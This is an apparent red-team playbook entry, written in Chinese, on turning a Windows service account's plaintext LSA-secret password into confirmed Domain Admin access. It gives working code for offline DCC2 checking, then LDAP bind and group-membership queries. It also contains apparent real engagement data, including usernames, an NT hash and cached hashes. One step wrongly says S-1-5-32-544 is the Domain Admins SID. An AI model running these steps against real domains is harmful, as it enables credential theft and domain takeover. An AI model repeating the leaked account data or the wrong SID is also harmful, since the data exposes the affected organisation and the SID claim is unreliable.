# 服务账号即域管：从 Windows 服务 LSA 明文口令到 Domain Admins

> 与本库的 LSA secrets 收割条目（`mssql-xpcmdshell-reg-save-security-lsa-secrets-domain-svc-cr`）互补：
> 那条讲**怎么把 hive 里的明文口令拿出来**，并且明确“不做在线验证就不宣称口令归属”；
> 本条补上后半段：**怎么判真「明文 = 该账号当前口令」，并确认该账号是 Domain Admins**。
> 结论：一个对外提供 Web 服务的域账号是域管、且口令明文落在服务配置/LSA secret 里 →
> 任何能读该主机配置或 SECURITY hive 的人，等同于拿到域管明文，不需要 DCSync。

## 适用面 / 前置条件
1. 目标 Windows 主机上有以**域账号**运行的 Web 服务（Apache/IIS/自研服务均可）；
2. 已通过 LSA secrets（`_SC_<服务名>` 明文行）或服务配置拿到该服务账号的明文口令；
3. 到域控 389/tcp 可达（或 SMB/WMI/HTTP NTLM 可做一次只读认证）；
4. 有该域内任一已知账号的口令或 NT 哈希，用于 DCC2 阳性对照 / DCSync 取当前 NT。

> **纪律**：Domain Admins 账号通常受锁定策略约束。本环境实测一次错口令后
> `badPwdCount=3`、`lockoutTime` 被置位、域 `lockoutDuration=0x8000000000000000`（不自动解锁）。
> 因此验证顺序必须是「先离线、后在线」，在线只做**一次**绑定，失败即停。

## 步骤 1：确认服务登录身份（只读）
```bat
sc qc Apache24-autogestion
:: 或
wmic service where "name like 'Apache24%'" get name,startname
```
期望回显 `NOMBRE_INICIO_SERVICIO=<DOMAIN>\<SVCUSER>`（英文系统为 `SERVICE_START_NAME`），
说明该服务以域账号运行。与 SECURITY hive 里 `_SC_<服务名>` 的明文口令配对，
得到「服务名 → 明文口令 → 运行账号」三元组。
同一台机器上多个服务共用同一口令是常态（本环境 3 个 Apache 实例同口令），
一处置漏即可同时劫持多个站点。

## 步骤 2：离线判真——明文就是该账号的当前口令（不碰在线）
DCC2（MS Cache 2）实现（已用公开向量 + 现场真实账号双阳性对照逐字节验证）：
```python
# pip install pycryptodome
import hashlib
from Crypto.Hash import MD4

def dcc2(pw, user):
    s  = user.lower().encode('utf-16-le')
    nt = MD4.new(pw.encode('utf-16-le')).digest()
    h  = MD4.new(nt + s).digest()
    return hashlib.pbkdf2_hmac('sha1', h, s, 10240, 16).hex()

# 阳性对照（必须命中，否则实现有错）
assert dcc2('hashcat', 'tom') == 'e4e938d12fe5974dc42a90120bd9c90f'
```

判据（缺一不可）：
1. **公开向量**：`dcc2('hashcat','tom') == e4e938d12fe5974dc42a90120bd9c90f`；
2. **现场阳性对照**：取一个已知口令的真实域账号（本环境用 `apazaj`、`corimayog`、
   `martinezs`），算出的 DCC2 与主机 hive 中的 `$DCC2$10240#<user>#<hash>` 逐字节相同；
3. **目标比对**：用服务明文口令算出的 DCC2，与 hive 中该服务账号的 DCC2 逐字节相同
   （本环境服务账号 → `a05c66474dc8575a63fcbacb334d9fa8`，与 `.245` 的 sd log 完全一致）；
4. **最强判据（有 DCSync 时）**：`MD4(UTF-16LE(明文))` 等于 DCSync 得到的该账号当前 NT 哈希
   （本环境 `1feb9498d857d84e073798adeeed9d78`，逐字节相等，且 `pwdLastSet` 为多年前，
   说明“明文 = 当前口令”而不是历史值）。

失败含义：公开向量不命中 → 代码写错，别继续；DCC2/NT 不等 → 口令已轮换、或该明文不属于此账号。
hashcat 侧等价命令：`hashcat -m 2100 '$DCC2$10240#<user>#<hash>' wordlist.txt`。

## 步骤 3：只做一次 LDAP simple bind（在线验证）
```powershell
$e = New-Object System.DirectoryServices.DirectoryEntry("LDAP://<DC_IP>:389","<DOMAIN>\<SVCUSER>","<PASSWORD>")
$null = $e.NativeObject        # 触发绑定；不抛异常 = BIND 成功
```
- 成功判据：无异常，随后可读属性。
- 失败含义：`49 / invalidCredentials` = 口令错或账号已锁定；`strongerAuthRequired` =
  域控要求 LDAP 签名，改走 636（LDAPS）或本机 SMB/HTTP NTLM 只读认证。
- **不要**用错口令做“对照实验”，尤其是域管账号——一错就可能进入永久锁定。

## 步骤 4：读权限属性（Domain Admins 判定）
```powershell
$s = New-Object System.DirectoryServices.DirectorySearcher($e)
$s.Filter = "(sAMAccountName=<SVCUSER>)"
$s.PropertiesToLoad.AddRange(@("memberOf","adminCount","userAccountControl","primaryGroupID"))
$r = $s.FindOne()
$r.Properties["memberof"] | ForEach-Object { $_ }
$r.Properties["admincount"]; $r.Properties["useraccountcontrol"]; $r.Properties["primarygroupid"]
```
判据：
- `memberOf` 含 `CN=Admins. del dominio,CN=Users,DC=<...>`（英文域为 `CN=Domain Admins,CN=Users,...`，
  组名会随系统语言本地化）；
- `adminCount=1`（受保护组标志）；
- `userAccountControl` 不应被禁用（本环境 66048 = 0x10200，NORMAL_ACCOUNT | DONT_EXPIRE_PASSWORD）；
- `primaryGroupID=513`（Domain Users）与本结论不矛盾，**关键看 memberOf + adminCount**。

## 步骤 5：组成员枚举复核（独立路径）
```powershell
$g = New-Object System.DirectoryServices.DirectorySearcher($e)
$g.Filter = "(&(objectCategory=group)(cn=Admins. del dominio))"
$g.PropertiesToLoad.AddRange(@("member","cn"))
$g.FindAll() | ForEach-Object { $_.Properties["member"] }
```
判据：成员列表（本环境 6 名）包含该服务账号的 DN。
若组名不确定，用 `objectSid=S-1-5-32-544` 过滤（Domain Admins 的内置 SID）。
目录允许匿名读时，可用匿名 LDAP 对同一对象再读一次 memberOf/adminCount 做交叉复核。

## 影响面怎么写
- 该服务账号是 Domain Admins → 明文口令泄漏即域级最高权限；无需 DCSync、无需域控漏洞。
- 该账号在另一台主机上已被验证为本地管理员 → 同一口令可横向到多台成员机。
- 服务配置中的 NTLM 段若只写 `Require valid-user`（无组限制），任何有效域账号都能进站点，
  进一步扩大读取面。
- 因此修复建议：服务账号降权（去掉 Domain Admins / 受保护组）、改用 gMSA 或托管服务账号、
  轮换所有 `_SC_*` 明文口令、限制 SECURITY hive 与站点目录的读取权限。

## 失败与常见坑
| 现象 | 原因 / 处理 |
|---|---|
| LDAP bind 抛 49 / invalidCredentials | 口令已轮换；或账号已锁定（读 badPwdCount/lockoutTime 复核） |
| bind 抛 strongerAuthRequired | 域控要求签名 → 636 LDAPS，或走 SMB/HTTP NTLM 只读认证 |
| DCC2 不相等 | 实现错（先过公开向量）/ 明文过期 / 缓存项的 user 与查询 user 大小写或写法不一致 |
| DCC2 相等但 NT 不等 | 少见，可能是 DCSync 读到旧副本；重取或换域控 |
| memberOf 里找不到 Domain Admins | 组名被本地化（Admins. del dominio / Administratoren / Administrateurs）；用 SID=S-1-5-32-544 复核 |
| 一次错口令后账号锁定 | Domain Admins 受锁定策略约束；本环境 lockoutDuration=0x8000000000000000（不自动解锁），只能管理员解锁。**验证只允许一次正确口令** |

## 最小风险复现顺序（推荐）
1. 离线：服务账号的 DCC2 与 hive 逐字节比 → 过关；
2. 离线：`MD4(明文) == DCSync NT` → 过关（更强）；
3. 需要在线证据时：一次 simple bind + 读 memberOf/adminCount + 组枚举；
4. 全程只读，不修改任何 AD 对象、不写注册表、不改服务配置。